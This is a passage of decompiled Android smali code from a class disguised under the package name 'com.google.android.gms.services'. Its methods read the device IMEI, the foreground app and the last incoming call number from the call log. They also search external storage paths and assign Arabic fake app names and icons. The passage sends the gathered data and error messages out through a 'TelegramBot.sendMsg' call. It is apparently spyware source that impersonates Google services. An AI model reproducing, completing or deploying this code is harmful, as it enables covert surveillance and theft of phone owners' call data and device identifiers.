    invoke-virtual/range {v0 .. v5}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v1

    .line 364
    invoke-interface {v1}, Landroid/database/Cursor;->getCount()I

    move-result v0

    .line 365
    invoke-interface {v1}, Landroid/database/Cursor;->close()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 368
    :goto_0
    return v0

    :catch_0
    move-exception v0

    const/4 v0, 0x0

    goto :goto_0
.end method

.method private static getExternalStoragePath()Ljava/lang/String;
    .locals 8

    .prologue
    const/4 v1, 0x0

    const/4 v4, 0x1

    const/4 v2, 0x0

    .line 2175
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const/4 v3, 0x0

    invoke-virtual {v0, v3}, Landroid/content/Context;->getExternalFilesDirs(Ljava/lang/String;)[Ljava/io/File;

    move-result-object v0

    .line 2176
    if-eqz v0, :cond_1

    array-length v3, v0

    if-le v3, v4, :cond_1

    .line 2177
    const/4 v2, 0x1

    aget-object v0, v0, v2

    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    .line 2179
    const-string v2, "/Android"

    invoke-virtual {v0, v2}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    move-result v2

    .line 2180
    if-lez v2, :cond_0

    .line 2181
    const/4 v3, 0x0

    invoke-virtual {v0, v3, v2}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object v0

    .line 2222
    :cond_0
    :goto_0
    return-object v0

    .line 2187
    :cond_1
    const/4 v0, 0x7

    new-array v4, v0, [Ljava/lang/String;

    const/4 v0, 0x0

    .line 2188
    const-string v3, "/storage/sdcard1"

    aput-object v3, v4, v0

    const/4 v0, 0x1

    .line 2189
    const-string v3, "/storage/extSdCard"

    aput-object v3, v4, v0

    const/4 v0, 0x2

    .line 2190
    const-string v3, "/storage/external_SD"

    aput-object v3, v4, v0

    const/4 v0, 0x3

    .line 2191
    const-string v3, "/storage/ext_sd"

    aput-object v3, v4, v0

    const/4 v0, 0x4

    .line 2192
    const-string v3, "/mnt/sdcard2"

    aput-object v3, v4, v0

    const/4 v0, 0x5

    .line 2193
    const-string v3, "/mnt/extSdCard"

    aput-object v3, v4, v0

    const/4 v0, 0x6

    .line 2194
    const-string v3, "/storage/emulated/1"

    aput-object v3, v4, v0

    .line 2197
    array-length v5, v4

    move v3, v2

    :goto_1
    if-lt v3, v5, :cond_3

    .line 2205
    new-instance v0, Ljava/io/File;

    const-string v3, "/storage"

    invoke-direct {v0, v3}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 2206
    invoke-virtual {v0}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object v3

    .line 2207
    if-eqz v3, :cond_2

    .line 2208
    array-length v4, v3

    move v0, v2

    :goto_2
    if-lt v0, v4, :cond_5

    :cond_2
    :goto_3
    move-object v0, v1

    .line 2222
    goto :goto_0

    .line 2197
    :cond_3
    aget-object v0, v4, v3

    .line 2198
    new-instance v6, Ljava/io/File;

    invoke-direct {v6, v0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 2199
    invoke-virtual {v6}, Ljava/io/File;->exists()Z

    move-result v7

    if-eqz v7, :cond_4

    invoke-virtual {v6}, Ljava/io/File;->canRead()Z

    move-result v6

    if-nez v6, :cond_0

    .line 2197
    :cond_4
    add-int/lit8 v0, v3, 0x1

    move v3, v0

    goto :goto_1

    .line 2208
    :cond_5
    aget-object v2, v3, v0

    .line 2209
    invoke-virtual {v2}, Ljava/io/File;->isDirectory()Z

    move-result v5

    if-eqz v5, :cond_7

    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v5

    const-string v6, "/storage/emulated"

    invoke-virtual {v5, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_7

    .line 2210
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v5

    const-string v6, "/storage/self"

    invoke-virtual {v5, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_7

    .line 2211
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v5

    const-string v6, "/storage/emulated/0"

    invoke-virtual {v5, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_7

    .line 2212
    new-instance v5, Ljava/io/File;

    const-string v6, "DCIM"

    invoke-direct {v5, v2, v6}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 2213
    invoke-virtual {v5}, Ljava/io/File;->exists()Z

    move-result v5

    if-nez v5, :cond_6

    invoke-virtual {v2}, Ljava/io/File;->canRead()Z

    move-result v5

    if-eqz v5, :cond_7

    .line 2214
    :cond_6
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-object v0

    goto/16 :goto_0

    .line 2208
    :cond_7
    add-int/lit8 v0, v0, 0x1

    goto :goto_2

    .line 2219
    :catch_0
    move-exception v0

    .line 2220
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u26a0\ufe0f \u062e\u0637\u0623 \u0641\u064a \u0627\u0644\u0628\u062d\u062b \u0639\u0646 SD: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_3
.end method

.method private static getFakeAppName(Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .prologue
    .line 1457
    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    move-result v0

    sparse-switch v0, :sswitch_data_0

    .line 1466
    :cond_0
    const-string v0, "\u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a"

    :goto_0
    return-object v0

    .line 1457
    :sswitch_0
    const-string v0, "camera"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1461
    const-string v0, "\u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    goto :goto_0

    .line 1457
    :sswitch_1
    const-string v0, "calculator"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1459
    const-string v0, "\u0627\u0644\u0622\u0644\u0629 \u0627\u0644\u062d\u0627\u0633\u0628\u0629"

    goto :goto_0

    .line 1457
    :sswitch_2
    const-string v0, "calendar"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1460
    const-string v0, "\u0627\u0644\u062a\u0642\u0648\u064a\u0645"

    goto :goto_0

    .line 1457
    :sswitch_3
    const-string v0, "maps"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1465
    const-string v0, "\u0627\u0644\u062e\u0631\u0627\u0626\u0637"

    goto :goto_0

    .line 1457
    :sswitch_4
    const-string v0, "email"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1463
    const-string v0, "\u0627\u0644\u0628\u0631\u064a\u062f \u0627\u0644\u0625\u0644\u0643\u062a\u0631\u0648\u0646\u064a"

    goto :goto_0

    .line 1457
    :sswitch_5
    const-string v0, "music"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1462
    const-string v0, "\u0627\u0644\u0645\u0648\u0633\u064a\u0642\u0649"

    goto :goto_0

    .line 1457
    :sswitch_6
    const-string v0, "store"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1464
    const-string v0, "\u0627\u0644\u0645\u062a\u062c\u0631"

    goto :goto_0

    .line 1457
    :sswitch_7
    const-string v0, "settings"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 1458
    const-string v0, "\u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a"

    goto :goto_0

    .line 1457
    :sswitch_data_0
    .sparse-switch
        -0x51863cdb -> :sswitch_0
        -0x43dc94fe -> :sswitch_1
        -0xaa104c2 -> :sswitch_2
        0x330697 -> :sswitch_3
        0x5c24b9c -> :sswitch_4
        0x636ee25 -> :sswitch_5
        0x68af8e1 -> :sswitch_6
        0x5582bc23 -> :sswitch_7
    .end sparse-switch
.end method

.method private static getFileExtension(Ljava/lang/String;)Ljava/lang/String;
    .locals 2

    .prologue
    .line 2512
    const-string v0, "."

    invoke-virtual {p0, v0}, Ljava/lang/String;->lastIndexOf(Ljava/lang/String;)I

    move-result v0

    .line 2513
    if-lez v0, :cond_0

    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result v1

    add-int/lit8 v1, v1, -0x1

    if-ge v0, v1, :cond_0

    .line 2514
    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 2516
    :goto_0
    return-object v0

    :cond_0
    const-string v0, ""

    goto :goto_0
.end method

.method private static getFileIcon(Ljava/lang/String;)Ljava/lang/String;
    .locals 2

    .prologue
    .line 6510
    const-string v0, "."

    invoke-virtual {p0, v0}, Ljava/lang/String;->lastIndexOf(Ljava/lang/String;)I

    move-result v0

    add-int/lit8 v0, v0, 0x1

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v0

    .line 6511
    invoke-virtual {v0}, Ljava/lang/String;->hashCode()I

    move-result v1

    sparse-switch v1, :sswitch_data_0

    .line 6523
    :cond_0
    :goto_0
    const-string v0, "\ud83d\udcc4"

    :goto_1
    return-object v0

    .line 6511
    :sswitch_0
    const-string v1, "7z"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6521
    :cond_1
    const-string v0, "\ud83d\udddc\ufe0f"

    goto :goto_1

    .line 6511
    :sswitch_1
    const-string v1, "gz"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1

    goto :goto_0

    :sswitch_2
    const-string v1, "md"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6519
    :cond_2
    const-string v0, "\ud83d\udcc4"

    goto :goto_1

    .line 6511
    :sswitch_3
    const-string v1, "3gp"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6513
    :cond_3
    const-string v0, "\ud83c\udfa5"

    goto :goto_1

    .line 6511
    :sswitch_4
    const-string v1, "apk"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6520
    const-string v0, "\ud83d\udce6"

    goto :goto_1

    .line 6511
    :sswitch_5
    const-string v1, "avi"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_3

    goto :goto_0

    :sswitch_6
    const-string v1, "doc"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6516
    :cond_4
    const-string v0, "\ud83d\udcd8"

    goto :goto_1

    .line 6511
    :sswitch_7
    const-string v1, "gif"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6512
    :cond_5
    const-string v0, "\ud83d\uddbc\ufe0f"

    goto :goto_1

    .line 6511
    :sswitch_8
    const-string v1, "htm"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6522
    :cond_6
    const-string v0, "\ud83c\udf10"

    goto :goto_1

    .line 6511
    :sswitch_9
    const-string v1, "jpg"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_5

    goto :goto_0

    :sswitch_a
    const-string v1, "m4a"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6514
    :cond_7
    const-string v0, "\ud83c\udfb5"

    goto :goto_1

    .line 6511
    :sswitch_b
    const-string v1, "log"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_2

    goto :goto_0

    :sswitch_c
    const-string v1, "mkv"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_3

    goto/16 :goto_0

    :sswitch_d
    const-string v1, "mp3"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_7

    goto/16 :goto_0

    :sswitch_e
    const-string v1, "mp4"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_3

    goto/16 :goto_0

    :sswitch_f
    const-string v1, "mov"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_3

    goto/16 :goto_0

    :sswitch_10
    const-string v1, "ogg"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_7

    goto/16 :goto_0

    :sswitch_11
    const-string v1, "pdf"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6515
    const-string v0, "\ud83d\udcd5"

    goto/16 :goto_1

    .line 6511
    :sswitch_12
    const-string v1, "php"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_6

    goto/16 :goto_0

    :sswitch_13
    const-string v1, "png"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_5

    goto/16 :goto_0

    :sswitch_14
    const-string v1, "ppt"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6518
    :cond_8
    const-string v0, "\ud83d\udcd9"

    goto/16 :goto_1

    .line 6511
    :sswitch_15
    const-string v1, "rar"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1

    goto/16 :goto_0

    :sswitch_16
    const-string v1, "tar"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1

    goto/16 :goto_0

    :sswitch_17
    const-string v1, "txt"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_2

    goto/16 :goto_0

    :sswitch_18
    const-string v1, "wav"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_7

    goto/16 :goto_0

    :sswitch_19
    const-string v1, "xls"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6517
    :cond_9
    const-string v0, "\ud83d\udcd7"

    goto/16 :goto_1

    .line 6511
    :sswitch_1a
    const-string v1, "zip"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1

    goto/16 :goto_0

    :sswitch_1b
    const-string v1, "docx"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_4

    goto/16 :goto_0

    :sswitch_1c
    const-string v1, "flac"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_7

    goto/16 :goto_0

    :sswitch_1d
    const-string v1, "html"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_6

    goto/16 :goto_0

    :sswitch_1e
    const-string v1, "jpeg"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_5

    goto/16 :goto_0

    :sswitch_1f
    const-string v1, "pptx"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_8

    goto/16 :goto_0

    :sswitch_20
    const-string v1, "webp"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_5

    goto/16 :goto_0

    :sswitch_21
    const-string v1, "xlsx"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_9

    goto/16 :goto_0

    :sswitch_data_0
    .sparse-switch
        0x723 -> :sswitch_0
        0xcf3 -> :sswitch_1
        0xd97 -> :sswitch_2
        0xcc5c -> :sswitch_3
        0x17a1c -> :sswitch_4
        0x17ad4 -> :sswitch_5
        0x18538 -> :sswitch_6
        0x18fc4 -> :sswitch_7
        0x194e1 -> :sswitch_8
        0x19be1 -> :sswitch_9
        0x19fda -> :sswitch_a
        0x1a344 -> :sswitch_b
        0x1a698 -> :sswitch_c
        0x1a6f0 -> :sswitch_d
        0x1a6f1 -> :sswitch_e
        0x1a714 -> :sswitch_f
        0x1ad8f -> :sswitch_10
        0x1b0f2 -> :sswitch_11
        0x1b178 -> :sswitch_12
        0x1b229 -> :sswitch_13
        0x1b274 -> :sswitch_14
        0x1b823 -> :sswitch_15
        0x1bfa5 -> :sswitch_16
        0x1c270 -> :sswitch_17
        0x1caec -> :sswitch_18
        0x1cfff -> :sswitch_19
        0x1d721 -> :sswitch_1a
        0x2f2240 -> :sswitch_1b
        0x2fff68 -> :sswitch_1c
        0x3107ab -> :sswitch_1d
        0x31e068 -> :sswitch_1e
        0x349c84 -> :sswitch_1f
        0x379f9c -> :sswitch_20
        0x383059 -> :sswitch_21
    .end sparse-switch
.end method

.method private static getForegroundApp()Ljava/lang/String;
    .locals 10

    .prologue
    const/4 v6, 0x0

    .line 5062
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x15

    if-lt v0, v1, :cond_3

    .line 5063
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "usagestats"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/usage/UsageStatsManager;

    .line 5064
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    .line 5065
    const/4 v1, 0x0

    const-wide/16 v2, 0x2710

    sub-long v2, v4, v2

    invoke-virtual/range {v0 .. v5}, Landroid/app/usage/UsageStatsManager;->queryUsageStats(IJJ)Ljava/util/List;

    move-result-object v0

    .line 5066
    if-eqz v0, :cond_3

    .line 5068
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v2

    move-object v1, v6

    :cond_0
    :goto_0
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    move-result v0

    if-nez v0, :cond_1

    .line 5073
    if-eqz v1, :cond_3

    .line 5074
    invoke-virtual {v1}, Landroid/app/usage/UsageStats;->getPackageName()Ljava/lang/String;

    move-result-object v0

    .line 5079
    :goto_1
    return-object v0

    .line 5068
    :cond_1
    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/usage/UsageStats;

    .line 5069
    if-eqz v1, :cond_2

    invoke-virtual {v0}, Landroid/app/usage/UsageStats;->getLastTimeUsed()J

    move-result-wide v4

    invoke-virtual {v1}, Landroid/app/usage/UsageStats;->getLastTimeUsed()J
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-wide v8

    cmp-long v3, v4, v8

    if-lez v3, :cond_0

    :cond_2
    move-object v1, v0

    .line 5070
    goto :goto_0

    :catch_0
    move-exception v0

    :cond_3
    move-object v0, v6

    .line 5079
    goto :goto_1
.end method

.method public static getIMEI()Ljava/lang/String;
    .locals 2

    .prologue
    .line 417
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "phone"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/telephony/TelephonyManager;

    invoke-virtual {v0}, Landroid/telephony/TelephonyManager;->getDeviceId()Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-object v0

    .line 419
    :goto_0
    return-object v0

    :catch_0
    move-exception v0

    const-string v0, "\u063a\u064a\u0631 \u0645\u062a\u0627\u062d"

    goto :goto_0
.end method

.method private static getIconResource(Ljava/lang/String;)I
    .locals 2

    .prologue
    const v0, 0x1080049

    .line 1443
    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    move-result v1

    sparse-switch v1, :sswitch_data_0

    .line 1452
    :cond_0
    :goto_0
    return v0

    .line 1443
    :sswitch_0
    const-string v1, "camera"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1447
    const v0, 0x1080037

    goto :goto_0

    .line 1443
    :sswitch_1
    const-string v1, "calculator"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1445
    const v0, 0x108003e

    goto :goto_0

    .line 1443
    :sswitch_2
    const-string v1, "calendar"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1446
    const v0, 0x1080054

    goto :goto_0

    .line 1443
    :sswitch_3
    const-string v1, "maps"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1451
    const v0, 0x1080043

    goto :goto_0

    .line 1443
    :sswitch_4
    const-string v1, "email"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1449
    const v0, 0x1080050

    goto :goto_0

    .line 1443
    :sswitch_5
    const-string v1, "music"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1448
    const v0, 0x1080024

    goto :goto_0

    .line 1443
    :sswitch_6
    const-string v1, "store"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_0

    .line 1450
    const v0, 0x108003f

    goto :goto_0

    .line 1443
    :sswitch_7
    const-string v1, "settings"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-nez v1, :cond_0

    goto :goto_0

    :sswitch_data_0
    .sparse-switch
        -0x51863cdb -> :sswitch_0
        -0x43dc94fe -> :sswitch_1
        -0xaa104c2 -> :sswitch_2
        0x330697 -> :sswitch_3
        0x5c24b9c -> :sswitch_4
        0x636ee25 -> :sswitch_5
        0x68af8e1 -> :sswitch_6
        0x5582bc23 -> :sswitch_7
    .end sparse-switch
.end method

.method private static getLastIncomingNumber()Ljava/lang/String;
    .locals 8

    .prologue
    .line 4888
    const-string v6, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    .line 4890
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "android.permission.READ_CALL_LOG"

    invoke-virtual {v0, v1}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I

    move-result v0

    if-eqz v0, :cond_0

    .line 4891
    const-string v0, "\u26a0\ufe0f \u0644\u0627 \u062a\u0648\u062c\u062f \u0635\u0644\u0627\u062d\u064a\u0629 \u0644\u0642\u0631\u0627\u0621\u0629 \u0633\u062c\u0644 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4917
    :goto_0
    return-object v6

    .line 4896
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    .line 4897
    sget-object v1, Landroid/provider/CallLog$Calls;->CONTENT_URI:Landroid/net/Uri;

    .line 4898
    const/4 v2, 0x1

    new-array v2, v2, [Ljava/lang/String;

    const/4 v3, 0x0

    const-string v4, "number"

    aput-object v4, v2, v3

    .line 4899
    const-string v3, "type = ?"

    .line 4900
    const/4 v4, 0x1

    new-array v4, v4, [Ljava/lang/String;

    const/4 v5, 0x0

    const/4 v7, 0x1

    invoke-static {v7}, Ljava/lang/String;->valueOf(I)Ljava/lang/String;

    move-result-object v7

    aput-object v7, v4, v5

    .line 4901
    const-string v5, "date DESC"

    .line 4896
    invoke-virtual/range {v0 .. v5}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v1

    .line 4904
    if-eqz v1, :cond_1

    invoke-interface {v1}, Landroid/database/Cursor;->moveToFirst()Z

    move-result v0

    if-eqz v0, :cond_1

    .line 4905
    const/4 v0, 0x0

    invoke-interface {v1, v0}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v0

    .line 4906
    if-eqz v0, :cond_2

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_2

    const-string v2, "-1"

    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_2

    const-string v2, "0"

    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result v2

    if-nez v2, :cond_2

    .line 4908
    :try_start_1
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcde *[ DEBUG ]* \u0622\u062e\u0631 \u0631\u0642\u0645 \u0648\u0627\u0631\u062f: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4910
    :goto_1
    invoke-interface {v1}, Landroid/database/Cursor;->close()V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    :goto_2
    move-object v6, v0

    .line 4917
    goto :goto_0

    .line 4912
    :cond_1
    :try_start_2
    const-string v0, "\ud83d\udcde *[ DEBUG ]* \u0644\u0627 \u062a\u0648\u062c\u062f \u0645\u0643\u0627\u0644\u0645\u0627\u062a \u0648\u0627\u0631\u062f\u0629 \u0641\u064a \u0627\u0644\u0633\u062c\u0644"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    move-object v0, v6

    .line 4914
    goto :goto_2

    :catch_0
    move-exception v1

    move-object v0, v6

    .line 4915
    :goto_3
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c \u062e\u0637\u0623 \u0641\u064a \u0642\u0631\u0627\u0621\u0629 \u0622\u062e\u0631 \u0645\u0643\u0627\u0644\u0645\u0629 \u0648\u0627\u0631\u062f\u0629: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

